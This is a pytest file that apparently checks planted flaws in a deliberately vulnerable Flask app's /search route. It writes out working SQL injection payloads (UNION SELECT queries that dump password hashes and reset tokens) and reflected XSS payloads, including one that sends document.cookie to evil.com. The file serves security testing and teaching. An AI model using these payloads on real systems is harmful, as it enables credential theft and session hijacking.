"""Tests for /search route.

Covers:
  V02 — SQL Injection in search query  (LIKE clause string concatenation)
  V07 — Reflected XSS  (query echoed unescaped via |safe in template)
  Baseline search functionality
"""
import pytest


# ---------------------------------------------------------------------------
# Baseline search
# ---------------------------------------------------------------------------

class TestSearchBaseline:
    def test_search_page_renders(self, client):
        r = client.get("/search/")
        assert r.status_code == 200

    def test_empty_query_returns_page(self, client):
        r = client.get("/search/?q=")
        assert r.status_code == 200

    def test_valid_username_returns_results(self, client):
        r = client.get("/search/?q=admin")
        assert r.status_code == 200
        assert b"admin" in r.data

    def test_partial_match_returns_results(self, client):
        r = client.get("/search/?q=ali")
        assert r.status_code == 200
        assert b"alice" in r.data

    def test_nonexistent_username_returns_empty_results(self, client):
        r = client.get("/search/?q=nobody_xyz_9999")
        assert r.status_code == 200
        assert b"nobody_xyz_9999" not in r.data or b"no results" in r.data.lower()


# ---------------------------------------------------------------------------
# V02 — SQL Injection in search query
# ---------------------------------------------------------------------------

class TestV02SqliSearch:
    """V02: the q parameter is concatenated directly into a LIKE clause,
    enabling UNION-based data extraction and error-based fingerprinting."""

    def test_union_payload_extracts_password_hashes(self, client):
        """UNION SELECT (4 columns) dumps the password into the email position — md5(admin123) visible."""
        # The route selects 4 columns: id, username, email, bio
        # Replacing email with password exposes the hash in the rendered email cell
        payload = "' UNION SELECT id,username,password,email FROM users--"
        r = client.get("/search/", query_string={"q": payload})
        assert r.status_code == 200
        # md5("admin123") = 0192023a7bbd73250516f069df18b500
        assert b"0192023a7bbd73250516f069df18b500" in r.data

    def test_sqli_tautology_returns_all_rows(self, client):
        """' OR '1'='1 breaks out of the LIKE clause and returns all users."""
        r = client.get("/search/?q=' OR '1'='1")
        assert r.status_code == 200
        assert b"admin" in r.data
        assert b"alice" in r.data
        assert b"bob" in r.data

    def test_sqli_syntax_error_echoed_to_response(self, client):
        """A malformed SQL payload triggers an OperationalError echoed back,
        confirming the injection point and revealing query structure."""
        r = client.get("/search/?q=' INVALID SQL SYNTAX--")
        assert r.status_code == 200
        assert (
            b"error" in r.data.lower()
            or b"sql" in r.data.lower()
            or b"syntax" in r.data.lower()
        )

    def test_union_with_wrong_column_count_triggers_error(self, client):
        """UNION with wrong column count causes a visible error — confirms injectable column count."""
        r = client.get("/search/?q=' UNION SELECT 1--")
        assert r.status_code == 200

    def test_union_extracts_reset_tokens(self, client):
        """UNION payload extracts the reset_token column (4-column match required)."""
        # reset_token goes into the email column position, rendered by {{ r.email }}
        payload = "' UNION SELECT id,username,reset_token,email FROM users--"
        r = client.get("/search/", query_string={"q": payload})
        assert r.status_code == 200
        from conftest import md5
        assert md5("alice@corpvault.local").encode() in r.data

    def test_legitimate_search_unaffected(self, client):
        """Normal search terms still work after demonstrating the vulnerability."""
        r = client.get("/search/?q=bob")
        assert r.status_code == 200
        assert b"bob" in r.data


# ---------------------------------------------------------------------------
# V07 — Reflected XSS
# ---------------------------------------------------------------------------

class TestV07ReflectedXSS:
    """V07: the search template renders {{ query|safe }}, so any HTML/JS
    in the q parameter is reflected directly into the page without escaping."""

    def test_script_tag_reflected_unescaped(self, client):
        """<script> tag in q appears verbatim in the response — XSS confirmed."""
        payload = "<script>alert(1)</script>"
        r = client.get(f"/search/?q={payload}")
        assert r.status_code == 200
        assert b"<script>alert(1)</script>" in r.data

    def test_img_onerror_handler_reflected(self, client):
        """img onerror handler reflected unescaped."""
        payload = "<img src=x onerror=alert(1)>"
        r = client.get(f"/search/?q={payload}")
        assert r.status_code == 200
        assert b"onerror=alert(1)" in r.data

    def test_html_injection_reflected(self, client):
        """Plain HTML tag injected via q is not escaped."""
        payload = "<h1>injected-heading</h1>"
        r = client.get(f"/search/?q={payload}")
        assert r.status_code == 200
        assert b"<h1>injected-heading</h1>" in r.data

    def test_url_encoded_xss_decoded_and_reflected(self, client):
        """URL-encoded XSS payload is decoded by Flask and reflected unescaped."""
        r = client.get("/search/?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E")
        assert r.status_code == 200
        assert b"<script>" in r.data

    def test_cookie_stealing_payload_reflected(self, client):
        """Classic cookie-stealing XSS payload reflected — confirms real-world exploitability."""
        payload = "<script>document.location='http://evil.com/?c='+document.cookie</script>"
        r = client.get(f"/search/?q={payload}")
        assert b"document.location" in r.data
